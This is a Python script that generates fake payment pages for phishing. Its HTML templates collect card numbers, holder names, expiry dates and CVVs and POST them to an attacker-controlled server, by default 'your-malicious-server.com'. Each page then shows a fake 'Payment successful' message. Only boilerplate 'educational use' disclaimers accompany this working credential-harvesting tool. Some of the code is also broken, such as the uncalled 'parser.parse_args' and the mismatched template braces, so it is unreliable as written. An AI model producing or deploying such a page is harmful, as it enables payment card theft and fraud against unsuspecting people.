import os
import datetime
import random
import json
import argparse

class FakePaymentPageGenerator:
    """
    Generates a standalone HTML file for a fake payment page.
    This tool is designed to look like a legitimate payment form and will POST data
    to a specified target URL (your malicious server).

    WARNING: This tool is intended for ethical hacking and educational purposes only.
    Creating and deploying fake payment pages for fraudulent purposes is illegal and unethical.
    The developer is not responsible for any misuse or damage caused by this software.
    """

    def __init__(self, output_dir="fake_payment_pages", target_url="http://your-malicious-server.com/collect_data"):
        self.output_dir = output_dir
        self.target_url = target_url
        if not os.path.exists(self.output_dir):
            os.makedirs(self.output_dir)

        self.templates = {
            "default": self._get_default_template(),
            "simple": self._get_simple_template()
        }

    def _get_default_template(self):
        return """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Secure Payment - Final Step</title>
    <style>
        body {{ font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background-color: #f0f2f5; display: flex; justify-content: center; align-items: center; min-height: 100vh; margin: 0; }}
        .payment-container {{ background-color: #ffffff; padding: 30px; border-radius: 8px; box-shadow: 0 4px 12px rgba(0, 0, 0, 0.1); width: 100%; max-width: 400px; text-align: center; }}
        h2 {{ color: #333; margin-bottom: 25px; font-size: 24px; }}
        .input-group {{ margin-bottom: 20px; text-align: left; }}
        label {{ display: block; color: #555; font-size: 14px; margin-bottom: 8px; font-weight: bold; }}
        input[type="text"], input[type="email"], input[type="tel"], input[type="password"] {{ width: calc(100% - 20px); padding: 12px 10px; border: 1px solid #ddd; border-radius: 5px; font-size: 16px; box-sizing: border-box; }}
        .card-details {{ display: flex; justify-content: space-between; gap: 10px; }}
        .card-details input {{ width: calc(50% - 15px); }}
        button {{ background-color: #007bff; color: white; padding: 12px 25px; border: none; border-radius: 5px; cursor: pointer; font-size: 18px; font-weight: bold; transition: background-color 0.3s ease; width: 100%; }}
        button:hover {{ background-color: #0056b3; }}
        .message {{ margin-top: 20px; font-size: 14px; color: #dc3545; }}
    </style>
</head>
<body>
    <div class="payment-container">
        <h2>Complete Your Secure Payment</h2>
        <form id="paymentForm">
            {form_fields}
            <button type="submit">Pay Now</button>
            <p class="message" id="responseMessage"></p>
        </form>
    </div>

    <script>
        document.getElementById('paymentForm').addEventListener('submit', async function(event) {
            event.preventDefault();

            const formData = new FormData(event.target);
            const data = Object.fromEntries(formData.entries());

            const responseMessage = document.getElementById('responseMessage');
            responseMessage.style.color = '#007bff';
            responseMessage.textContent = 'Processing payment...';

            try {
                const response = await fetch('{target_url}', {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json'
                    },
                    body: JSON.stringify(data)
                });

                if (response.ok) {
                    responseMessage.style.color = '#28a745';
                    responseMessage.textContent = 'Payment successful! Redirecting...';
                } else {
                    const errorData = await response.json();
                    responseMessage.style.color = '#dc3545';
                    responseMessage.textContent = `Payment failed: ${errorData.message || response.statusText}`;
                }
            } catch (error) {
                responseMessage.style.color = '#dc3545';
                responseMessage.textContent = `An error occurred: ${error.message}`;
            }
        });

        // Basic input formatting for card number and expiry date
        document.getElementById('card_number').addEventListener('input', function (e) {
            e.target.value = e.target.value.replace(/\D/g, '').replace(/(\d{{4}})(?!$)/g, '$1 ');
        });

        document.getElementById('expiry_date').addEventListener('input', function (e) {
            e.target.value = e.target.value.replace(/\D/g, '').replace(/(\d{{2}})(?!$)/g, '$1/');
        });
    </script>
</body>
</html>
        """

    def _get_simple_template(self):
        return """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Simple Payment Form</title>
    <style>
        body {{ font-family: sans-serif; background-color: #f4f4f4; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }}
        .container {{ background-color: #fff; padding: 20px; border-radius: 5px; box-shadow: 0 2px 5px rgba(0,0,0,0.1); width: 300px; }}
        h2 {{ text-align: center; color: #333; }}
        .form-group {{ margin-bottom: 15px; }}
        label {{ display: block; margin-bottom: 5px; color: #555; }}
        input[type="text"], input[type="email"], input[type="tel"], input[type="password"] {{ width: 100%; padding: 8px; box-sizing: border-box; border: 1px solid #ddd; border-radius: 4px; }}
        button {{ width: 100%; padding: 10px; background-color: #5cb85c; color: white; border: none; border-radius: 4px; cursor: pointer; font-size: 16px; }}
        button:hover {{ background-color: #4cae4c; }}
        .message {{ margin-top: 15px; text-align: center; font-size: 14px; color: #dc3545; }}
    </style>
</head>
<body>
    <div class="container">
        <h2>Payment Details</h2>
        <form id="paymentForm">
            {form_fields}
            <button type="submit">Submit Payment</button>
            <p class="message" id="responseMessage"></p>
        </form>
    </div>

    <script>
        document.getElementById('paymentForm').addEventListener('submit', async function(event) {
            event.preventDefault();

            const formData = new FormData(event.target);
            const data = Object.fromEntries(formData.entries());

            const responseMessage = document.getElementById('responseMessage');
            responseMessage.style.color = '#007bff';
            responseMessage.textContent = 'Processing...';

            try {
                const response = await fetch('{target_url}', {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json'
                    },
                    body: JSON.stringify(data)
                });

                if (response.ok) {
                    responseMessage.style.color = '#28a745';
                    responseMessage.textContent = 'Success! Redirecting...';
                } else {
                    const errorData = await response.json();
                    responseMessage.style.color = '#dc3545';
                    responseMessage.textContent = `Failed: ${errorData.message || response.statusText}`;
                }
            } catch (error) {
                responseMessage.style.color = '#dc3545';
                responseMessage.textContent = `An error occurred: ${error.message}`;
            }
        });
    </script>
</body>
</html>
        """

    def _generate_form_fields(self, fields):
        html_fields = []
        for field in fields:
            field_type = field.get("type", "text")
            field_name = field.get("name")
            field_label = field.get("label", field_name.replace("_", " ").title())
            field_placeholder = field.get("placeholder", "")
            field_required = "required" if field.get("required", False) else ""
            field_maxlength = f"maxlength=\"{field.get("maxlength", '')}\"" if field.get("maxlength") else ""

            if field_name == "card_number":
                html_fields.append(f"""
            <div class="input-group">
                <label for="{field_name}">{field_label}</label>
                <input type="{field_type}" id="{field_name}" name="{field_name}" placeholder="{field_placeholder}" {field_maxlength} {field_required}>
            </div>
            <div class="input-group">
                <label for="card_holder">Card Holder Name</label>
                <input type="text" id="card_holder" name="card_holder" placeholder="Full Name" required>
            </div>
            <div class="card-details">
                <div class="input-group" style="flex: 1;">
                    <label for="expiry_date">Expiry Date (MM/YY)</label>
                    <input type="text" id="expiry_date" name="expiry_date" placeholder="MM/YY" maxlength="5" required>
                </div>
                <div class="input-group" style="flex: 1;">
                    <label for="cvv">CVV</label>
                    <input type="text" id="cvv" name="cvv" placeholder="XXX" maxlength="4" required>
                </div>
            </div>
                """)
            elif field_name == "expiry_date" or field_name == "cvv":
                # These are handled within the card_number block for default template
                pass
            else:
                html_fields.append(f"""
            <div class="input-group">
                <label for="{field_name}">{field_label}</label>
                <input type="{field_type}" id="{field_name}" name="{field_name}" placeholder="{field_placeholder}" {field_maxlength} {field_required}>
            </div>
                """)
        return "\n".join(html_fields)

    def generate_page(self, template_name="default", fields=None):
        """
        Generates the fake payment page HTML.
        :param template_name: Name of the template to use (e.g., "default", "simple").
        :param fields: A list of dictionaries defining custom form fields.
                       Each dictionary should have 'name', 'label', 'type', 'placeholder', 'required', 'maxlength'.
        """
        if template_name not in self.templates:
            print(f"[-] Error: Template '{template_name}' not found. Available templates: {list(self.templates.keys())}")
            return

        selected_template = self.templates[template_name]

        if fields is None:
            # Default fields for payment page
            fields = [
                {"name": "card_number", "label": "Card Number", "type": "text", "placeholder": "XXXX XXXX XXXX XXXX", "maxlength": "19", "required": True},
                {"name": "expiry_date", "label": "Expiry Date (MM/YY)", "type": "text", "placeholder": "MM/YY", "maxlength": "5", "required": True},
                {"name": "cvv", "label": "CVV", "type": "text", "placeholder": "XXX", "maxlength": "4", "required": True},
            ]

        form_fields_html = self._generate_form_fields(fields)

        html_content = selected_template.format(
            form_fields=form_fields_html,
            target_url=self.target_url
        )

        file_path = os.path.join(self.output_dir, f"fake_payment_page_{template_name}.html")
        with open(file_path, "w") as f:
            f.write(html_content)
        print(f"[+] Fake payment page generated at: {file_path}")
        print(f"[+] Remember to configure your malicious server at: {self.target_url}")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Fake Payment Page Generator.")
    parser.add_argument("--output_dir", default="fake_payment_pages",
                        help="Directory to save the generated HTML file.")
    parser.add_argument("--target_url", default="http://your-malicious-server.com/collect_data",
                        help="URL where the collected data will be POSTed.")
    parser.add_argument("--template", default="default",
                        choices=["default", "simple"],
                        help="Choose a template for the payment page.")
    parser.add_argument("--fields", type=json.loads,
                        help='JSON string of custom form fields. E.g., (''[{"name": "username", "type": "text"}, {"name": "password", "type": "password"}]''')
                        
    args = parser.parse_args
    generator = FakePaymentPageGenerator(output_dir=args.output_dir, target_url=args.target_url)
    generator.generate_page(template_name=args.template, fields=args.fields)

    print("\n[LEGAL DISCLAIMER] This tool is for educational and simulated purposes only. Do not use for illegal activities.")
    